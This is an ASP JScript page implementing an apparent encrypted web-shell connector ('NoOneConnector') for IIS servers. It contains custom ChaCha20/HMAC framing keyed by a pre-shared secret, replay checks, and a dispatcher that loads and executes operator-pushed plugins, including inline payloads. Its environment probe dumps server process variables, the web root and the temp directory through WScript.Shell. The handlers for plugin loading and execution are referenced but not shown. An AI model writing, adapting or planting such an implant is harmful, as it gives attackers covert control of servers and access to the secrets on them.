<%@ Language="JScript" %><%
var NNEP_HEADER_SIZE = 48;
var NNEP_NONCE_SIZE = 12;
var NNEP_TAG_SIZE = 16;
var NNEP_MIN_FRAME = 76;
var NNEP_VER = 5;
var NNEP_SUITE_CHACHA_HMAC = 4;
var NNEP_DOMAIN_STATELESS = 0x50;
var NNEP_MAX_PAYLOAD = 262144;
var NNEP_MAX_FRAME_PAYLOAD = 1048576;
var NNEP_MAX_CACHED = 16;
var NNEP_MAX_CACHE_BYTES = 2097152;
var NNEP_MAX_ERR_DETAIL = 512;
var NNEP_FLAG_RESP = 1;
var NNEP_FLAG_ERROR = 16;
var NNEP_FLAG_BOOTSTRAP = 32;
var NNEP_FLAG_DUPLEX = 64;
var NNEP_SAFE_INT = 9007199254740991;
var NNEP_SHA256_K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2
];

function nnepStrToBytes(s) {
    var out = [], i;
    for (i = 0; i < s.length; i++) {
        var c = s.charCodeAt(i);
        if (c < 0x80) {
            out.push(c);
        } else if (c < 0x800) {
            out.push(0xc0 | (c >> 6), 0x80 | (c & 0x3f));
        } else if (c >= 0xd800 && c <= 0xdbff && i + 1 < s.length) {
            var low = s.charCodeAt(++i);
            var cp = 0x10000 + ((c - 0xd800) << 10) + (low - 0xdc00);
            out.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
        } else {
            out.push(0xe0 | (c >> 12), 0x80 | ((c >> 6) & 0x3f), 0x80 | (c & 0x3f));
        }
    }
    return out;
}

function nnepBytesToStr(b, off, len) {
    var s = "", i = off, end = off + len;
    while (i < end) {
        var c = b[i++] & 255, cp;
        if (c < 128) s += String.fromCharCode(c);
        else if ((c & 224) === 192 && i < end) { cp = ((c & 31) << 6) | (b[i++] & 63); s += String.fromCharCode(cp); }
        else if ((c & 240) === 224 && i + 1 < end) { cp = ((c & 15) << 12) | ((b[i++] & 63) << 6) | (b[i++] & 63); s += String.fromCharCode(cp); }
        else if ((c & 248) === 240 && i + 2 < end) { cp = ((c & 7) << 18) | ((b[i++] & 63) << 12) | ((b[i++] & 63) << 6) | (b[i++] & 63); cp -= 65536; s += String.fromCharCode(0xd800 + (cp >> 10), 0xdc00 + (cp & 1023)); }
        else s += String.fromCharCode(c);
    }
    return s;
}

var NNEP_CP1252_DEC = {8364:128,8218:130,402:131,8222:132,8230:133,8224:134,8225:135,710:136,8240:137,352:138,8249:139,338:140,381:142,8216:145,8217:146,8220:147,8221:148,8226:149,8211:150,8212:151,732:152,8482:153,353:154,8250:155,339:156,382:158,376:159};
function nnepRawStrToBytes(s) {
    var out = [], i, c;
    for (i = 0; i < s.length; i++) {
        c = s.charCodeAt(i);
        out[i] = c > 255 ? (NNEP_CP1252_DEC[c] || (c & 0xff)) : c;
    }
    return out;
}

function nnepBytesToRawStr(b, off, len) {
    var s = "", i;
    for (i = 0; i < len; i++) s += String.fromCharCode(b[off + i] & 0xff);
    return s;
}

function nnepHexToBytes(h) {
    var out = [], i;
    for (i = 0; i < h.length; i += 2) {
        out[i >> 1] = parseInt(h.substr(i, 2), 16) & 0xff;
    }
    return out;
}

function nnepBytesToHex(b) {
    var hex = "0123456789abcdef", out = "", i;
    for (i = 0; i < b.length; i++) {
        var v = b[i] & 0xff;
        out += hex.charAt((v >>> 4) & 0x0f) + hex.charAt(v & 0x0f);
    }
    return out;
}

function nnepBytesToBase64(b, urlSafe) {
    var alpha = urlSafe
        ? "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
        : "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    var out = "", i, n = b.length, b0, b1, b2;
    for (i = 0; i < n; i += 3) {
        b0 = b[i] & 0xff;
        b1 = (i + 1 < n) ? (b[i + 1] & 0xff) : 0;
        b2 = (i + 2 < n) ? (b[i + 2] & 0xff) : 0;
        out += alpha.charAt(b0 >>> 2);
        out += alpha.charAt(((b0 & 3) << 4) | (b1 >>> 4));
        if (i + 1 < n) {
            out += alpha.charAt(((b1 & 15) << 2) | (b2 >>> 6));
        } else if (!urlSafe) {
            out += "=";
        }
        if (i + 2 < n) {
            out += alpha.charAt(b2 & 63);
        } else if (!urlSafe) {
            out += "=";
        }
    }
    return out;
}

function nnepBase64ToBytes(s, urlSafe) {
    if (typeof s !== "string") return null;
    s = s.replace(/^\s+|\s+$/g, "");
    if (s.length === 0) return null;
    if (urlSafe) {
        if (s.indexOf("+") >= 0 || s.indexOf("/") >= 0) return null;
        s = s.replace(/-/g, "+").replace(/_/g, "/").replace(/=+$/, "");
        var rem = s.length % 4;
        if (rem === 1) return null;
        if (rem === 2) s += "==";
        else if (rem === 3) s += "=";
    } else {
        if ((s.length % 4) !== 0) return null;
    }
    if (!/^[A-Za-z0-9+/]+={0,2}$/.test(s)) return null;
    var alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    var out = [], i, c0, c1, c2, c3, n = s.length;
    for (i = 0; i < n; i += 4) {
        c0 = alpha.indexOf(s.charAt(i));
        c1 = alpha.indexOf(s.charAt(i + 1));
        c2 = s.charAt(i + 2) === "=" ? -1 : alpha.indexOf(s.charAt(i + 2));
        c3 = s.charAt(i + 3) === "=" ? -1 : alpha.indexOf(s.charAt(i + 3));
        if (c0 < 0 || c1 < 0 || (s.charAt(i + 2) !== "=" && c2 < 0) || (s.charAt(i + 3) !== "=" && c3 < 0)) return null;
        out.push(((c0 << 2) | (c1 >>> 4)) & 0xff);
        if (c2 >= 0) out.push((((c1 & 15) << 4) | (c2 >>> 2)) & 0xff);
        if (c3 >= 0) out.push((((c2 & 3) << 6) | c3) & 0xff);
    }
    return out;
}

function nnepConcat(a, b) {
    var out = [], i;
    for (i = 0; i < a.length; i++) out[i] = a[i];
    for (i = 0; i < b.length; i++) out[a.length + i] = b[i];
    return out;
}

function nnepSlice(a, off, len) {
    var out = [], i;
    for (i = 0; i < len; i++) out[i] = a[off + i];
    return out;
}

function nnepConstEq(a, b) {
    if (!a || !b || a.length !== b.length) return false;
    var diff = 0, i;
    for (i = 0; i < a.length; i++) diff |= (a[i] ^ b[i]) & 0xff;
    return diff === 0;
}

function nnepReadBE32(b, off) {
    return (((b[off] & 0xff) << 24) | ((b[off + 1] & 0xff) << 16) |
        ((b[off + 2] & 0xff) << 8) | (b[off + 3] & 0xff)) >>> 0;
}

function nnepWriteBE32(b, off, v) {
    b[off] = (v >>> 24) & 0xff;
    b[off + 1] = (v >>> 16) & 0xff;
    b[off + 2] = (v >>> 8) & 0xff;
    b[off + 3] = v & 0xff;
}

function nnepReadLE32(b, off) {
    return ((b[off] & 0xff) | ((b[off + 1] & 0xff) << 8) |
        ((b[off + 2] & 0xff) << 16) | ((b[off + 3] & 0xff) << 24)) | 0;
}

function nnepWriteLE32(b, off, v) {
    b[off] = v & 0xff;
    b[off + 1] = (v >>> 8) & 0xff;
    b[off + 2] = (v >>> 16) & 0xff;
    b[off + 3] = (v >>> 24) & 0xff;
}

function nnepRotr(x, n) { return (x >>> n) | (x << (32 - n)); }
function nnepRotl(x, n) { return (x << n) | (x >>> (32 - n)); }

function nnepSha256(msg) {
    var len = msg.length;
    var padLen = Math.floor((len + 9 + 63) / 64) * 64;
    var padded = [], i, off;
    for (i = 0; i < padLen; i++) padded[i] = 0;
    for (i = 0; i < len; i++) padded[i] = msg[i] & 0xff;
    padded[len] = 0x80;
    var bitHi = Math.floor(len / 0x20000000);
    var bitLo = (len * 8) >>> 0;
    nnepWriteBE32(padded, padLen - 8, bitHi);
    nnepWriteBE32(padded, padLen - 4, bitLo);

    var h0 = 0x6a09e667 | 0, h1 = 0xbb67ae85 | 0, h2 = 0x3c6ef372 | 0, h3 = 0xa54ff53a | 0;
    var h4 = 0x510e527f | 0, h5 = 0x9b05688c | 0, h6 = 0x1f83d9ab | 0, h7 = 0x5be0cd19 | 0;
    var w = [];

    for (off = 0; off < padLen; off += 64) {
        for (i = 0; i < 16; i++) w[i] = nnepReadBE32(padded, off + i * 4) | 0;
        for (i = 16; i < 64; i++) {
            var s0 = nnepRotr(w[i - 15], 7) ^ nnepRotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
            var s1 = nnepRotr(w[i - 2], 17) ^ nnepRotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
            w[i] = (w[i - 16] + s0 + w[i - 7] + s1) | 0;
        }
        var a = h0, b = h1, c = h2, d = h3, e = h4, f = h5, g = h6, h = h7;
        for (i = 0; i < 64; i++) {
            var S1 = nnepRotr(e, 6) ^ nnepRotr(e, 11) ^ nnepRotr(e, 25);
            var ch = (e & f) ^ ((~e) & g);
            var t1 = (h + S1 + ch + NNEP_SHA256_K[i] + w[i]) | 0;
            var S0 = nnepRotr(a, 2) ^ nnepRotr(a, 13) ^ nnepRotr(a, 22);
            var maj = (a & b) ^ (a & c) ^ (b & c);
            var t2 = (S0 + maj) | 0;
            h = g; g = f; f = e; e = (d + t1) | 0;
            d = c; c = b; b = a; a = (t1 + t2) | 0;
        }
        h0 = (h0 + a) | 0; h1 = (h1 + b) | 0; h2 = (h2 + c) | 0; h3 = (h3 + d) | 0;
        h4 = (h4 + e) | 0; h5 = (h5 + f) | 0; h6 = (h6 + g) | 0; h7 = (h7 + h) | 0;
    }
    var out = [];
    nnepWriteBE32(out, 0, h0); nnepWriteBE32(out, 4, h1);
    nnepWriteBE32(out, 8, h2); nnepWriteBE32(out, 12, h3);
    nnepWriteBE32(out, 16, h4); nnepWriteBE32(out, 20, h5);
    nnepWriteBE32(out, 24, h6); nnepWriteBE32(out, 28, h7);
    return out;
}

function nnepHmacSha256(key, data) {
    var k = key.length > 64 ? nnepSha256(key) : key;
    var inner = [], outer = [], i;
    for (i = 0; i < 64; i++) {
        var kb = i < k.length ? (k[i] & 0xff) : 0;
        inner[i] = kb ^ 0x36;
        outer[i] = kb ^ 0x5c;
    }
    for (i = 0; i < data.length; i++) inner[64 + i] = data[i] & 0xff;
    var ih = nnepSha256(inner);
    for (i = 0; i < 32; i++) outer[64 + i] = ih[i];
    return nnepSha256(outer);
}

function nnepQR(w, a, b, c, d) {
    w[a] = (w[a] + w[b]) | 0; w[d] = nnepRotl(w[d] ^ w[a], 16);
    w[c] = (w[c] + w[d]) | 0; w[b] = nnepRotl(w[b] ^ w[c], 12);
    w[a] = (w[a] + w[b]) | 0; w[d] = nnepRotl(w[d] ^ w[a], 8);
    w[c] = (w[c] + w[d]) | 0; w[b] = nnepRotl(w[b] ^ w[c], 7);
}

function nnepChaCha20Xor(key, counter, nonce, src) {
    var s = [
        0x61707865, 0x3320646e, 0x79622d32, 0x6b206574,
        0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
    ];
    var i, off, r;
    for (i = 0; i < 8; i++) s[4 + i] = nnepReadLE32(key, i * 4);
    s[13] = nnepReadLE32(nonce, 0);
    s[14] = nnepReadLE32(nonce, 4);
    s[15] = nnepReadLE32(nonce, 8);

    var dst = [], w = [], block = [];
    for (off = 0; off < src.length; off += 64) {
        s[12] = counter | 0;
        counter++;
        for (i = 0; i < 16; i++) w[i] = s[i];
        for (r = 0; r < 10; r++) {
            nnepQR(w, 0, 4, 8, 12); nnepQR(w, 1, 5, 9, 13);
            nnepQR(w, 2, 6, 10, 14); nnepQR(w, 3, 7, 11, 15);
            nnepQR(w, 0, 5, 10, 15); nnepQR(w, 1, 6, 11, 12);
            nnepQR(w, 2, 7, 8, 13); nnepQR(w, 3, 4, 9, 14);
        }
        for (i = 0; i < 16; i++) nnepWriteLE32(block, i * 4, (w[i] + s[i]) | 0);
        var n = src.length - off;
        if (n > 64) n = 64;
        for (i = 0; i < n; i++) dst[off + i] = (src[off + i] ^ block[i]) & 0xff;
    }
    return dst;
}


function nnepBin(b) { b._bin = true; return b; }
function nnepIsBin(v) { return v && typeof v.length === "number" && v._bin === true; }
function nnepStringBytes(s) { return nnepBin(nnepStrToBytes(s)); }
function nnepMap() { return {}; }
function nnepText(v) { return nnepIsBin(v) ? nnepBytesToStr(v, 0, v.length) : (v === null || v === undefined ? "" : "" + v); }
function nnepNumber(v, d) { if (v === null || v === undefined || v === "") return d; var n = Number(nnepText(v)); return isFinite(n) ? n : d; }
function nnepBool(v) { return v === true || v === 1 || v === "1" || v === "true"; }
function nnepWriteBE16(b, off, v) { b[off] = (v >>> 8) & 255; b[off + 1] = v & 255; }
function nnepEncodeNTLV(v) { var st = { n: 0 }; return nnepWriteValue(v, 0, st); }
function nnepWriteInt64(v) {
    var n = Math.abs(v), hi = Math.floor(n / 4294967296), lo = n - hi * 4294967296, out = [3, 0, 0, 0, 0, 0, 0, 0, 0];
    if (v < 0) { if (lo !== 0) { hi++; lo = 4294967296 - lo; } hi = -hi; }
    nnepWriteBE32(out, 1, hi); nnepWriteBE32(out, 5, lo); return out;
}
function nnepWriteValue(v, depth, st) {
    if (depth > 16 || ++st.n > 16384) throw new Error("NTLV limits exceeded");
    var out = [], i, keys, k, kb, vb, n, hi, lo, neg;
    if (v === null || v === undefined) return [0];
    if (typeof v === "boolean") return [1, v ? 1 : 0];
    if (typeof v === "number") {
        if (!isFinite(v) || Math.floor(v) !== v || Math.abs(v) > NNEP_SAFE_INT) throw new Error("unsafe integer");
        if (v >= -2147483648 && v <= 2147483647) { out = [2, 0, 0, 0, 0]; nnepWriteBE32(out, 1, v); return out; }
        neg = v < 0; n = Math.abs(v); hi = Math.floor(n / 4294967296); lo = n - hi * 4294967296;
        if (neg) { if (lo !== 0) { hi++; lo = 4294967296 - lo; } hi = -hi; }
        return nnepWriteInt64(v);
    }
    if (typeof v === "string") { vb = nnepStrToBytes(v); out = [4, 0, 0, 0, 0]; nnepWriteBE32(out, 1, vb.length); return nnepConcat(out, vb); }
    if (nnepIsBin(v)) { out = [5, 0, 0, 0, 0]; nnepWriteBE32(out, 1, v.length); return nnepConcat(out, v); }
    if (typeof v === "object") {
        if (v._ntlvType === "int64") return nnepWriteInt64(v.value);
        if (typeof v.length === "number") {
            out = [6, 0, 0, 0, 0]; nnepWriteBE32(out, 1, v.length);
            for (i = 0; i < v.length; i++) out = nnepConcat(out, nnepWriteValue(v[i], depth + 1, st)); return out;
        }
        keys = []; for (k in v) if (Object.prototype.hasOwnProperty.call(v, k)) keys.push(k); keys.sort();
        out = [7, 0, 0, 0, 0]; nnepWriteBE32(out, 1, keys.length);
        for (i = 0; i < keys.length; i++) { var outKey = keys[i].substr(0, 2) === "k_" ? keys[i].substr(2) : keys[i]; kb = nnepStrToBytes(outKey); if (kb.length > 65535) throw new Error("map key too long"); out.push((kb.length >>> 8) & 255, kb.length & 255); out = nnepConcat(out, kb); out = nnepConcat(out, nnepWriteValue(v[keys[i]], depth + 1, st)); }
        return out;
    }
    throw new Error("unsupported NTLV value");
}
function nnepDecodeNTLV(raw) {
    if (!raw || raw.length === 0) return null;
    var st = { off: 0, n: 0, raw: raw };
    try { var v = nnepReadValue(st, 0); return st.off === raw.length ? v : null; } catch (e) { return null; }
}
function nnepReadValue(st, depth) {
    if (depth > 16 || ++st.n > 16384 || st.off >= st.raw.length) throw new Error("NTLV limits");
    var tag = st.raw[st.off++], n, i, out, key, kl, hi, lo;
    if (tag === 0) return null;
    if (tag === 1) { if (st.off >= st.raw.length || st.raw[st.off] > 1) throw new Error("invalid bool"); return st.raw[st.off++] === 1; }
    if (tag === 2) { if (st.raw.length - st.off < 4) throw new Error("int32"); n = nnepReadBE32(st.raw, st.off); st.off += 4; return n >= 2147483648 ? n - 4294967296 : n; }
    if (tag === 3) { if (st.raw.length - st.off < 8) throw new Error("int64"); hi = nnepReadBE32(st.raw, st.off); lo = nnepReadBE32(st.raw, st.off + 4); st.off += 8; if (hi >= 2147483648) hi -= 4294967296; n = hi * 4294967296 + lo; if (Math.abs(n) > NNEP_SAFE_INT) throw new Error("unsafe int64"); return { _ntlvType: "int64", value: n }; }
    if (tag === 4 || tag === 5) { if (st.raw.length - st.off < 4) throw new Error("length field"); n = nnepReadBE32(st.raw, st.off); st.off += 4; if (n > st.raw.length - st.off) throw new Error("length"); out = nnepSlice(st.raw, st.off, n); st.off += n; return tag === 4 ? nnepBytesToStr(out, 0, n) : nnepBin(out); }
    if (tag === 6 || tag === 7) {
        if (st.raw.length - st.off < 4) throw new Error("container length field");
        n = nnepReadBE32(st.raw, st.off); st.off += 4; if (n * (tag === 6 ? 1 : 3) > st.raw.length - st.off) throw new Error("container length"); out = tag === 6 ? [] : {};
        for (i = 0; i < n; i++) {
            if (tag === 6) out.push(nnepReadValue(st, depth + 1));
            else {
                if (st.raw.length - st.off < 2) throw new Error("key length field");
                kl = (st.raw[st.off] << 8) | st.raw[st.off + 1]; st.off += 2;
                if (kl > st.raw.length - st.off) throw new Error("key length");
                key = nnepBytesToStr(st.raw, st.off, kl); st.off += kl;
                out["k_" + key] = nnepReadValue(st, depth + 1);
            }
        }
        return out;
    }
    throw new Error("unknown tag");
}
function nnepEncodeMap(m) { return nnepEncodeNTLV(m || {}); }
function nnepDecodeMap(raw) { if (!raw || raw.length === 0 || raw[0] !== 7) return null; return nnepDecodeNTLV(raw); }
function nnepGet(req, key) { var v = req["k_" + key]; return v === undefined ? null : v; }
function nnepGetStr(req, key) { return nnepText(nnepGet(req, key)); }
function nnepPut(m, k, v) { m["k_" + k] = v; }
function nnepErr(rt, code, detail) { var m = {}; nnepPut(m, "status", "error"); nnepPut(m, "error", code); nnepPut(m, "error_code", code); nnepPut(m, "runtime", rt); if (detail) nnepPut(m, "error_detail", nnepText(detail).substr(0, 512)); return m; }
function nnepData(rt, data) { var m = {}; nnepPut(m, "status", "ok"); nnepPut(m, "runtime", rt); nnepPut(m, "data", data || {}); return m; }
function nnepRuntimeLabel() { return "asp " + nnepRuntimeVersion(); }
function nnepRuntimeVersion() { if (typeof ScriptEngine === "function") return ScriptEngine() + " " + ScriptEngineMajorVersion() + "." + ScriptEngineMinorVersion(); return "JScript"; }
function nnepIsValidId(s) { return typeof s === "string" && /^[A-Za-z0-9._-]{1,64}$/.test(s); }
function nnepIsValidVer(s) { return typeof s === "string" && /^[A-Za-z0-9._+-]{1,32}$/.test(s); }
function nnepErrMsg(e) { return e && (e.message || e.description) ? "" + (e.message || e.description) : "" + e; }
function nnepRemoveFromArr(a, v) { var i; for (i = 0; i < a.length; i++) if (a[i] === v) { a.splice(i, 1); return; } }
function nnepBuildAAD(domain, dir, suite, bodyLen, outerNonce) {
    var aad = [domain & 255, dir & 255, suite & 255, 0, 0, 0, 0];
    nnepWriteBE32(aad, 3, bodyLen);
    return nnepConcat(aad, outerNonce);
}
function nnepDeriveRespOuterNonce(key, reqNonce, millis, counter) {
    var ctr = [0, 0, 0, 0];
    nnepWriteBE32(ctr, 0, counter);
    return nnepSlice(nnepHmacSha256(key, nnepConcat(nnepConcat(nnepConcat(nnepStrToBytes("nnep5/resp/outer"), reqNonce), nnepStrToBytes(millis)), ctr)), 0, 12);
}
function nnepDeriveRespNonce(key, reqNonce, now, millis, counter) { var out = [], ctr = [0, 0, 0, 0], h; nnepWriteBE32(out, 0, now); nnepWriteBE32(ctr, 0, counter); h = nnepHmacSha256(key, nnepConcat(nnepConcat(reqNonce, nnepStrToBytes(millis)), ctr)); for (var i = 0; i < 8; i++) out[4 + i] = h[i]; return out; }
function nnepRandomHex(n) { var seed = nnepStrToBytes(String(new Date().getTime()) + ":" + String(Math.random())); var h = nnepSha256(seed); return nnepBytesToHex(nnepSlice(h, 0, n)); }

function NoOneConnector(pskBytes, siteBaseID, runtimeFlags) {
    if (!pskBytes || pskBytes.length !== 32) throw new Error("PSK must be 32 bytes");
    var force = null;
    if (typeof siteBaseID === "string") { force = siteBaseID; siteBaseID = null; runtimeFlags = 0; }
    if (typeof runtimeFlags === "string") { force = runtimeFlags; runtimeFlags = 0; }
    if (!siteBaseID) siteBaseID = nnepSlice(nnepSha256(nnepConcat(nnepStrToBytes("NNEP2-EP"), pskBytes)), 0, 12);
    if (siteBaseID.length !== 12) throw new Error("SiteBaseID must be 12 bytes");
    this.siteBaseID = siteBaseID;
    var prk = nnepHmacSha256(siteBaseID, pskBytes);
    this.magic = nnepSlice(nnepHmacSha256(prk, nnepStrToBytes("nnep5/magic\x01")), 0, 2);
    this.c2eEncKey = nnepHmacSha256(prk, nnepStrToBytes("nnep5/c2e/enc\x01"));
    this.c2eMacKey = nnepHmacSha256(prk, nnepStrToBytes("nnep5/c2e/mac\x01"));
    this.e2cEncKey = nnepHmacSha256(prk, nnepStrToBytes("nnep5/e2c/enc\x01"));
    this.e2cMacKey = nnepHmacSha256(prk, nnepStrToBytes("nnep5/e2c/mac\x01"));
    this.runtimeFlags = runtimeFlags || 0;
    this.cacheMode = force || ((typeof Request !== "undefined") ? "ephemeral" : "process_mem");
    this.endpointID = nnepConcat(siteBaseID, [0, 0, 0, 0]);
    this.bootInstanceID = nnepRandomHex(8);
    this.pluginCache = {}; this.lruOrder = []; this.cacheBytes = 0;
    this.replayRing = new Array(256); this.replayNext = 0; this.replayCount = 0; this.responseCounter = 0;
}
NoOneConnector.prototype._acceptNonce = function(nonce) {
    if (this.cacheMode !== "process_mem") return true;
    var key = nnepBytesToHex(nonce), i;
    for (i = 0; i < this.replayCount; i++) if (this.replayRing[i] === key) return false;
    this.replayRing[this.replayNext] = key; this.replayNext = (this.replayNext + 1) % 256; if (this.replayCount < 256) this.replayCount++; return true;
};
NoOneConnector.prototype.handleInboundFrame = function(wire, nowUnixSec) {
    if (!wire || wire.length < NNEP_MIN_FRAME || wire.length > NNEP_MIN_FRAME + NNEP_MAX_FRAME_PAYLOAD) return null;
    var outerNonce = nnepSlice(wire, 0, NNEP_NONCE_SIZE), innerLen = wire.length - NNEP_NONCE_SIZE - NNEP_TAG_SIZE;
    var ct = nnepSlice(wire, NNEP_NONCE_SIZE, innerLen);
    var aad = nnepBuildAAD(NNEP_DOMAIN_STATELESS, 0, NNEP_SUITE_CHACHA_HMAC, innerLen, outerNonce);
    var want = nnepHmacSha256(this.c2eMacKey, nnepConcat(aad, ct)), diff = 0, i;
    for (i = 0; i < 16; i++) diff |= wire[wire.length - 16 + i] ^ want[i];
    if (diff) return null;
    var inner = nnepChaCha20Xor(this.c2eEncKey, 1, outerNonce, ct);
    if (inner[0] !== this.magic[0] || inner[1] !== this.magic[1] || (inner[2] >>> 4) !== NNEP_VER) return null;
    var mode = inner[2] & 15, flags = inner[3], suite = inner[4], n = ((inner[5] & 255) << 16) | ((inner[6] & 255) << 8) | (inner[7] & 255), now = nowUnixSec || Math.floor(new Date().getTime() / 1000);
    if (mode > 8 || (flags & 1) || (flags & (NNEP_FLAG_BOOTSTRAP | NNEP_FLAG_DUPLEX)) || suite !== NNEP_SUITE_CHACHA_HMAC || n > NNEP_MAX_FRAME_PAYLOAD || innerLen !== NNEP_HEADER_SIZE + n) return null;
    for (i = 0; i < 12; i++) if (inner[8 + i] !== this.siteBaseID[i]) return null;
    var reqNonce = nnepSlice(inner, 24, 12);
    if (Math.abs(now - nnepReadBE32(inner, 24)) > 120) return null;
    if (!this._acceptNonce(reqNonce)) return null;
    if (this.enforceInlineMode) {
        if ((flags & 4) !== 0) { this.allowInlineStageless = true; this.installedOnly = false; }
        else { this.allowInlineStageless = false; this.installedOnly = true; }
    }
    var trace = nnepSlice(inner, 36, 12), plain = nnepSlice(inner, NNEP_HEADER_SIZE, n);
    if (mode === 7 && n === 0) return this._pack(mode, [], 0, trace, now, reqNonce);
    if (mode !== 0 && mode !== 1) return null;
    var req = nnepDecodeMap(plain); if (!req) return null;
    var resp;
    try { resp = mode === 1 ? this._handshake(req) : this._dispatch(req); } catch (e) { resp = nnepErr(nnepRuntimeLabel(), "exec_failed", nnepErrMsg(e)); }
    nnepPut(resp, "boot_instance_id", this.bootInstanceID);
    var out = nnepEncodeMap(resp), outFlags = nnepGetStr(resp, "status") === "error" ? 16 : 0;
    if (out.length > NNEP_MAX_FRAME_PAYLOAD) { out = nnepEncodeMap(nnepErr(nnepRuntimeLabel(), "result_too_large", null)); outFlags = 16; }
    return this._pack(mode, out, outFlags, trace, now, reqNonce);
};
NoOneConnector.prototype._pack = function(mode, plain, flags, trace, now, reqNonce) {
    this.responseCounter++;
    var millis = String(new Date().getTime());
    var outerNonce = nnepDeriveRespOuterNonce(this.e2cMacKey, reqNonce, millis, this.responseCounter);
    var nonce = nnepDeriveRespNonce(this.e2cMacKey, reqNonce, now, millis, this.responseCounter);
    var n = plain.length;
    var h = [this.magic[0], this.magic[1], (NNEP_VER << 4) | mode, flags | 1, NNEP_SUITE_CHACHA_HMAC, (n >>> 16) & 255, (n >>> 8) & 255, n & 255];
    h = nnepConcat(h, this.endpointID); h = nnepConcat(h, nonce); h = nnepConcat(h, trace);
    var inner = nnepConcat(h, plain);
    var aad = nnepBuildAAD(NNEP_DOMAIN_STATELESS, 1, NNEP_SUITE_CHACHA_HMAC, inner.length, outerNonce);
    var ct = nnepChaCha20Xor(this.e2cEncKey, 1, outerNonce, inner);
    var tag = nnepSlice(nnepHmacSha256(this.e2cMacKey, nnepConcat(aad, ct)), 0, 16);
    return nnepConcat(nnepConcat(outerNonce, ct), tag);
};
NoOneConnector.prototype._handshake = function(req) {
    if (nnepNumber(nnepGet(req, "ver"), 0) !== NNEP_VER) return nnepErr(nnepRuntimeLabel(), "version_mismatch", null);
    var resident = this.cacheMode === "process_mem", cached = this._cachedPlugins(), m = nnepData(nnepRuntimeLabel(), null);
    nnepPut(m, "runtime", { language: "asp", version: nnepRuntimeVersion(), container: "iis-asp", os: "Windows_NT", arch: "AMD64", work_dir: this._workDir(), path_sep: "\\", worker_model: resident ? "resident" : "request", reactive: false });
    nnepPut(m, "capabilities", { memory_resident: resident, local_cache_store: resident ? "process_mem" : "none", websocket_upgrade: false, http2_trailers: false, chunked_streaming: false, reverse_outbound: false, stream_staged: false, host_track: "" });
    nnepPut(m, "limits", { max_payload_bytes: NNEP_MAX_PAYLOAD, max_cache_bytes: NNEP_MAX_CACHE_BYTES, max_cached_plugins: 16 });
    nnepPut(m, "cached_plugins", cached); nnepPut(m, "builtin_apis", ["sys.env_probe"]); return m;
};
NoOneConnector.prototype._workDir = function() { try { return "" + Server.MapPath("/"); } catch (e) { return ""; } };
NoOneConnector.prototype._dispatch = function(req) {
    var op = nnepGetStr(req, "op"), rt = nnepRuntimeLabel();
    if (op === "handshake") return this._handshake(req);
    if (op === "ping") { var p = {}; nnepPut(p, "status", "ok"); nnepPut(p, "pong", "1"); nnepPut(p, "runtime", rt); return p; }
    if (op === "echo") { var e = {}; for (var k in req) if (Object.prototype.hasOwnProperty.call(req, k) && k !== "k_op") e[k] = req[k]; nnepPut(e, "status", "ok"); nnepPut(e, "runtime", rt); return e; }
    if (op === "transport_stage") return nnepErr(rt, "capability_unsupported", null);
    if (this.installedOnly && op !== "plugin_exec" && !(op === "api.call" && nnepGetStr(req, "method") === "sys.env_probe")) return nnepErr(rt, "operation_denied", null);
    if (op === "api.call") return this._api(nnepGetStr(req, "method"), nnepGet(req, "args") || {});
    if (op === "plugin_load") return this._pluginLoad(req);
    if (op === "plugin_exec") return this._pluginExec(req, this.allowInlineStageless === true && nnepIsBin(nnepGet(req, "payload")) && !nnepBool(nnepGet(req, "cache")));
    if (op === "plugin_list") return this._pluginList();
    if (op === "plugin_unload") return this._pluginUnload(req);
    return nnepErr(rt, "unknown_op", null);
};
NoOneConnector.prototype._api = function(method, args) {
    if (method !== "sys.env_probe") return nnepErr(nnepRuntimeLabel(), "unknown_api", null);
    if (this.installedOnly) return this._installedExec({ k_plugin_id: "diag.sys_info", k_plugin_ver: "1.0.0", k_args: args });
    var data = {}, env = {}, caps = this._handshake({ k_ver: NNEP_VER }); nnepPut(data, "runtime", nnepGet(caps, "runtime"));
    try { var shell = Server.CreateObject("WScript.Shell"), proc = shell.Environment("PROCESS"), en = new Enumerator(proc); for (; !en.atEnd(); en.moveNext()) { var pair = "" + en.item(), eq = pair.indexOf("="); if (eq > 0) env["k_" + pair.substr(0, eq)] = pair.substr(eq + 1); } } catch (e) { nnepPut(data, "warning", "env_unavailable"); }
    nnepPut(data, "env", env); nnepPut(data, "temp_dir", this._tempDir()); nnepPut(data, "memory", { model: "request_scoped" }); return nnepData(nnepRuntimeLabel(), data);
};
NoOneConnector.prototype._tempDir = function() { try { return "" + Server.CreateObject("Scripting.FileSystemObject").GetSpecialFolder(2); } catch (e) { return ""; } };
